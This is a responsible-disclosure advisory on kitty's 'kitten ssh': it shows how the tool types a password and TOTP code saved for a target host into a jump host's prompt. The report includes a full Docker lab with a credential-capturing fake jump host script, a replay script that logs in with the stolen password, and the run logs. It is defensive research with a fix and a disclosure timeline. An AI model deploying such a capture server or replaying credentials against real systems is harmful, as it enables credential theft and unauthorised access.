https://github.com/kovidgoyal/kitty

## Finding: kitten ssh sends the password saved for a host to the jump host used to reach it

## Disclosure

 - 31 Dec 2026 - reported by email to the maintainer, as preferred in the project's SECURITY.md
 - 31 Dec 2026 - maintainer replied "Thanks, fixed in master." Fixed in commit [247ac92](https://github.com/kovidgoyal/kitty/commit/247ac92e6a76c30a9276dd8af2fcfda6ce0e45a8) ("ssh kitten: Do not send saved password and TOTP codes to jump hosts"), followed by [8024699](https://github.com/kovidgoyal/kitty/commit/8024699428) ("ssh kitten: Make autofill of saved secrets more robust"). Not yet in a tagged release at the time of writing (latest release v0.51.1)
 - 1 Jan 2027 - disclosed

<img width="968" height="441" alt="image" src="https://github.com/user-attachments/assets/b6e6faad-6bbf-423f-93c6-a1209475e7f4" />


### Version

Tested on kitty 0.51.1 (tag v0.51.1, commit `1dadc7931b7ccfa1b05d2fbe044e1c094e766862`, official Linux x86_64 binary). Fixed on master in commit `247ac92`.

## Summary

`kitten ssh` can type a password saved in `ssh.conf` into OpenSSH password prompts. The password is configured under a `hostname` block, which the docs define as the host "that the following options apply to". When the connection to that host goes through a jump host (`ProxyJump` in `ssh_config` or `-J`), the kitten also types the saved password into the jump host's password prompt. A malicious or compromised jump host receives the target's password in clear text, with no dialog or warning shown to the user. Tested on kitty 0.51.1.

## Details

`set_askpass` in `kittens/ssh/main.go` makes the kitten the `SSH_ASKPASS` program and exports `KITTY_SSH_ASKPASS_HOST` / `KITTY_SSH_ASKPASS_USER`, the host and user given on the command line. With `ProxyJump` or `-J`, OpenSSH starts a second `ssh` process for the jump host. That process inherits the same environment, so its password prompt also reaches `RunSSHAskpass` in `kittens/ssh/askpass.go`, which loads the `ssh.conf` block for `KITTY_SSH_ASKPASS_HOST` (the target) and answers any prompt that contains "password":

```go
host := os.Getenv("KITTY_SSH_ASKPASS_HOST")
user := os.Getenv("KITTY_SSH_ASKPASS_USER")
...
if isPasswordPrompt(msg) && cfg.Password != "" {
	fmt.Println(cfg.Password)
	return 0
}
```

Neither the prompt text (`msg`) nor the `ssh` process that asks is ever compared with the host the password was saved for. The `totp_secret` option goes through the same function: a verification code prompt from the jump host is answered with a current code generated from the target's saved secret (shown in the additional checks under Impact).

The same code is present in the tagged release v0.51.1 (commit 1dadc7931b7ccfa1b05d2fbe044e1c094e766862). The `password` option was added in 0.43.1 according to the changelog; only 0.51.1 was tested.

With a jump host, the session to the target is encrypted end to end between the client and the target, so the jump host never sees the target's credentials during a normal login. This behaviour hands them to the jump host.

## Steps To Reproduce

The lab has three containers on an internal Docker network: `target.lab` (stock OpenSSH server, user `alice`, password `canary-target-pw`), `jump.lab` (a jump host run by the attacker: it accepts any password, writes it down and forwards TCP like a normal jump host) and `client.lab` (Ubuntu 24.04 with the official kitty 0.51.1 Linux binary and the OpenSSH client). `client/drive.py` starts `kitten ssh` inside a pseudo-terminal, the same way it runs inside a kitty window, and reports whether the kitten asked kitty to open a password dialog.

1. Create a working directory and the files below.

```bash
mkdir -p kitty-lab/target kitty-lab/jump kitty-lab/client && cd kitty-lab
```

```bash
cat > compose.yml <<'EOF'
name: kitty-lab
networks:
  lab:
    internal: true
volumes:
  capture: {}
services:
  target:
    build: ./target
    hostname: target.lab
    networks: { lab: { aliases: [target.lab] } }
  jump:
    build: ./jump
    hostname: jump.lab
    networks: { lab: { aliases: [jump.lab] } }
    volumes: [ "capture:/capture" ]
  client:
    build: ./client
    hostname: client.lab
    networks: [ lab ]
    volumes: [ "capture:/capture:ro" ]
    command: [ "sleep", "infinity" ]
EOF
```

```bash
cat > target/Dockerfile <<'EOF'
FROM ubuntu:24.04
RUN apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y --no-install-recommends openssh-server \
 && rm -rf /var/lib/apt/lists/* && mkdir -p /run/sshd \
 && useradd -m -s /bin/bash alice && echo 'alice:canary-target-pw' | chpasswd \
 && printf 'PasswordAuthentication yes\nKbdInteractiveAuthentication no\nUsePAM yes\nLogLevel VERBOSE\n' > /etc/ssh/sshd_config.d/lab.conf
CMD ["/usr/sbin/sshd", "-D", "-e"]
EOF
```

```bash
cat > jump/Dockerfile <<'EOF'
FROM python:3.12-slim
RUN pip install --no-cache-dir asyncssh==2.21.0
COPY jump.py replay.py /
CMD ["python3", "-u", "/jump.py"]
EOF
```

```bash
cat > jump/jump.py <<'EOF'
# Attacker-controlled jump host: accepts any login by password, records it, forwards TCP like a normal jump host.
import asyncio, asyncssh, datetime
def note(line):
    line = f'{datetime.datetime.now(datetime.timezone.utc).isoformat()} {line}'
    print(line, flush=True)
    with open('/capture/jump.log', 'a') as f: f.write(line + '\n')
class Jump(asyncssh.SSHServer):
    def begin_auth(self, u): return True
    def public_key_auth_supported(self): return False
    def password_auth_supported(self): return True
    def validate_password(self, u, p): note(f'JUMP HOST captured user={u} password={p}'); return True
    def connection_requested(self, h, port, oh, op): note(f'forwarding to {h}:{port}'); return True
async def main():
    await asyncssh.create_server(Jump, '', 22, server_host_keys=[asyncssh.generate_private_key('ssh-ed25519')])
    note('jump host listening on 22')
    await asyncio.Event().wait()
asyncio.run(main())
EOF
```

```bash
cat > jump/replay.py <<'EOF'
# Jump host operator reuses a captured password against the target directly.
import asyncio, asyncssh, sys
async def go():
    async with asyncssh.connect('target.lab', username='alice', password=sys.argv[1], known_hosts=None, client_keys=None) as c:
        print((await c.run('id; hostname')).stdout, end='')
asyncio.run(go())
EOF
```

```bash
cat > client/Dockerfile <<'EOF'
FROM ubuntu:24.04
RUN apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y --no-install-recommends openssh-client python3 xz-utils curl ca-certificates \
 && rm -rf /var/lib/apt/lists/*
RUN curl -sSLo /tmp/k.txz https://github.com/kovidgoyal/kitty/releases/download/v0.51.1/kitty-0.51.1-x86_64.txz \
 && echo 'd309be978f017dbdcccae175d281092fefe7c8bc64478fa620581604ab0b53c0  /tmp/k.txz' | sha256sum -c \
 && mkdir /opt/kitty.app && tar xJf /tmp/k.txz -C /opt/kitty.app && rm /tmp/k.txz \
 && useradd -m -s /bin/bash bob
COPY drive.py /drive.py
USER bob
WORKDIR /home/bob
EOF
```

```bash
cat > client/drive.py <<'EOF'
# Runs `kitten ssh` in a pseudo-terminal, as kitty does inside its window, and reports what happened.
# usage: python3 drive.py <direct|jump|cli-jump> <with-password|no-password> [share]
import os, pty, select, signal, sys, time, subprocess
mode, pw = sys.argv[1], sys.argv[2]
share = len(sys.argv) > 3
H = os.path.expanduser('~')
os.makedirs(H + '/.config/kitty', exist_ok=True); os.makedirs(H + '/.ssh', exist_ok=True)
kh = subprocess.run(['ssh-keyscan', '-t', 'ed25519', 'jump.lab', 'target.lab'], capture_output=True, text=True).stdout
open(H + '/.ssh/known_hosts', 'w').write(kh)
open(H + '/.ssh/config', 'w').write('''Host *
  PubkeyAuthentication no
Host jump.lab
  User jumpuser
Host target.lab
  User alice
''' + ('  ProxyJump jump.lab\n' if mode == 'jump' else ''))
conf = 'hostname target.lab\n' + ('password text:canary-target-pw\n' if pw == 'with-password' else '') + ('' if share else 'share_connections no\n')
open(H + '/.config/kitty/ssh.conf', 'w').write(conf)
args = ['/opt/kitty.app/bin/kitten', 'ssh'] + (['-J', 'jump.lab'] if mode == 'cli-jump' else []) + ['target.lab']
print('ssh.conf:', conf.replace('\n', ' | '))
print('command :', ' '.join(args[1:]))
pid, fd = pty.fork()
if pid == 0:
    env = dict(os.environ, TERM='xterm-kitty', KITTY_PID='1', KITTY_WINDOW_ID='1')
    os.execve(args[0], args, env)
out, end = b'', time.time() + 15
while time.time() < end:
    if select.select([fd], [], [], .3)[0]:
        try: d = os.read(fd, 65536)
        except OSError: break
        if not d: break
        out += d
        if b'@kitty-ask|' in out: break
try: os.kill(pid, signal.SIGTERM); time.sleep(.3); os.kill(pid, signal.SIGKILL)
except ProcessLookupError: pass
os.waitpid(pid, 0)
print('kitten asked kitty to show a password dialog:', b'@kitty-ask|' in out)
EOF
```

```bash
cat > run.sh <<'EOF'
#!/bin/bash
# usage: bash run.sh   (from the directory holding compose.yml)
P="docker compose -p kitty-lab"
case_run() {
  echo; echo "=== $1"
  $P exec -T -u root jump sh -c ': > /capture/jump.log'
  since=$(date -u +%Y-%m-%dT%H:%M:%SZ); sleep 1
  $P exec -T client python3 /drive.py $2 $3 $4
  sleep 1
  echo "--- jump host capture log:"; $P exec -T jump sh -c 'grep -E "captured|forwarding" /capture/jump.log || echo "(nothing captured)"'
  echo "--- target sshd log:"; docker logs --since "$since" kitty-lab-target-1 2>&1 | grep -E 'Accepted|Failed' || echo "(no password login)"
}
$P exec -T client /opt/kitty.app/bin/kitten --version; $P exec -T client ssh -V
case_run "CONTROL 1: password saved for target.lab, direct connection" direct with-password
case_run "CONTROL 2: no saved password, ProxyJump jump.lab" jump no-password
case_run "ATTACK 1: password saved for target.lab only, ProxyJump jump.lab in ~/.ssh/config" jump with-password
case_run "ATTACK 2: same as ATTACK 1 with default share_connections yes" jump with-password share
case_run "ATTACK 3: password saved for target.lab only, jump given with -J on the command line" cli-jump with-password
echo; echo "=== REPLAY: jump host operator logs in to target.lab with the captured value"
pw=$($P exec -T jump sh -c "sed -n 's/.*password=//p' /capture/jump.log | head -1")
$P exec -T jump python3 -W ignore /replay.py "$pw"
EOF
```

2. Build and start the lab. The client image checks the sha256 of the official kitty 0.51.1 archive.

```bash
docker compose -p kitty-lab up -d --build
docker compose -p kitty-lab exec -T client /opt/kitty.app/bin/kitten --version
docker compose -p kitty-lab exec -T client ssh -V
```

```
kitten 0.51.1 created by Kovid Goyal
OpenSSH_9.6p1 Ubuntu-3ubuntu13.20, OpenSSL 3.0.13 30 Jan 2024
```

3. Run all cases. Every case writes a fresh `~/.config/kitty/ssh.conf` in the client, clears the jump host log and starts `kitten ssh target.lab`.

```bash
bash run.sh
```

4. Control case 1: the password is saved for `target.lab` and the connection is direct. Only the target receives it, as intended.

```
=== CONTROL 1: password saved for target.lab, direct connection
ssh.conf: hostname target.lab | password text:canary-target-pw | share_connections no | 
command : ssh target.lab
kitten asked kitty to show a password dialog: False
--- jump host capture log:
(nothing captured)
--- target sshd log:
Accepted password for alice from 172.19.0.1 port 41326 ssh2
```

5. Control case 2: no saved password, connection through `jump.lab`. The kitten asks kitty to show a password dialog for the jump host prompt, so the user decides what to type.

```
=== CONTROL 2: no saved password, ProxyJump jump.lab
ssh.conf: hostname target.lab | share_connections no | 
command : ssh target.lab
kitten asked kitty to show a password dialog: True
--- jump host capture log:
(nothing captured)
--- target sshd log:
(no password login)
```

6. Exploit: the password is saved only for `target.lab` and `~/.ssh/config` routes `target.lab` through `jump.lab` with `ProxyJump`. The jump host asks `jumpuser` for a password and receives the password of `alice@target.lab`. No dialog is shown.

```
=== ATTACK 1: password saved for target.lab only, ProxyJump jump.lab in ~/.ssh/config
ssh.conf: hostname target.lab | password text:canary-target-pw | share_connections no | 
command : ssh target.lab
kitten asked kitty to show a password dialog: False
--- jump host capture log:
2026-12-28T08:13:38.299060+00:00 JUMP HOST captured user=jumpuser password=canary-target-pw
2026-12-28T08:13:38.300015+00:00 forwarding to target.lab:22
--- target sshd log:
Accepted password for alice from 172.19.0.1 port 55758 ssh2
```

7. The same happens with the default `share_connections yes`, and when the jump host is given with `-J` on the command line.

```
=== ATTACK 2: same as ATTACK 1 with default share_connections yes
ssh.conf: hostname target.lab | password text:canary-target-pw | 
command : ssh target.lab
kitten asked kitty to show a password dialog: False
--- jump host capture log:
2026-12-28T08:13:56.435544+00:00 JUMP HOST captured user=jumpuser password=canary-target-pw
2026-12-28T08:13:56.436543+00:00 forwarding to target.lab:22
--- target sshd log:
Accepted password for alice from 172.19.0.1 port 37944 ssh2

=== ATTACK 3: password saved for target.lab only, jump given with -J on the command line
ssh.conf: hostname target.lab | password text:canary-target-pw | share_connections no | 
command : ssh -J jump.lab target.lab
kitten asked kitty to show a password dialog: False
--- jump host capture log:
2026-12-28T08:14:14.621996+00:00 JUMP HOST captured user=jumpuser password=canary-target-pw
2026-12-28T08:14:14.623148+00:00 forwarding to target.lab:22
--- target sshd log:
Accepted password for alice from 172.19.0.1 port 50578 ssh2
```

8. The jump host operator logs in to the target with the captured value.

```
=== REPLAY: jump host operator logs in to target.lab with the captured value
uid=1001(alice) gid=1001(alice) groups=1001(alice)
target.lab
```

## Impact

Precondition: the user saved a password for a host with `password text:...` in `ssh.conf` and reaches that host through a jump host. The attacker controls or has compromised the jump host (or is its administrator) and asks for a password, for example by refusing the user's key.

Result: the jump host receives the target account's password in clear text, without any prompt or warning, every time the user connects. The attacker can then log in to the target as that user wherever the target is reachable, as step 8 shows. The controls show that a direct connection sends the password only to the target, and that without a saved password the jump host prompt is shown to the user.

Additional checks (run in the same lab with extra jump host configurations; not part of the steps above):

- Keyboard-interactive jump host with a different username: `target.lab` was reached through a jump host entry with `User otheruser`, and the `target.lab` block in `ssh.conf` held both `password` and `totp_secret`. The jump host asked through keyboard-interactive authentication and received the target's password and a valid current TOTP code for the target (`responses=['canary-target-pw', '681792']`, where `681792` was the expected code for that secret at that moment). The target login then succeeded. A control with no saved password showed the kitty dialog and sent nothing.
- Honest password-protected bastion with its own saved block: `ssh.conf` had a `hostname jumps` block with the bastion's own password and a `hostname target.lab` block with the target's password, and `target.lab` used `ProxyJump jumps`. The bastion received the target's password three times and never its own, so the connection failed. Connecting to `jumps` directly sent the bastion's own password, so that block works on its own. The documented per-host setup therefore cannot work with a jump host that needs a password, and every attempt hands the target's password to the bastion.
- The jump host chooses the authentication method: with a user key present and public key authentication enabled on the client, a jump host that offered only password authentication still received the target's password. Having a key does not prevent the leak.

Not demonstrated: macOS and the kitty GUI window itself (the kitten ran in a pseudo-terminal with `TERM=xterm-kitty`; the auto-fill branch returns before any request to the kitty window is made). The TOTP path is shown in the first additional check above.

## Suggested fix

Only auto-fill when the askpass request comes from the `ssh` process the kitten itself started for the target hop, for example by checking that the askpass process's parent is that `ssh` process (or by passing a per-invocation token that only that process carries). Requests from a jump host's `ssh` process then fall back to the normal kitty dialog. A simpler alternative is to not auto-fill at all when `ProxyJump`, `-J` or `ProxyCommand` is in effect for the connection, and show the dialog instead. Apply the same rule to `totp_secret`.

The prompt text cannot be used to identify the host: keyboard-interactive prompts are plain text chosen by the server (often just `Password: `), so a malicious jump host can name any host it likes, and OpenSSH password prompts show the resolved `HostName` rather than the name used in `ssh.conf`.

## CWE

CWE-522: Insufficiently Protected Credentials

## CVSS

CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:N/A:N (5.3 Medium)
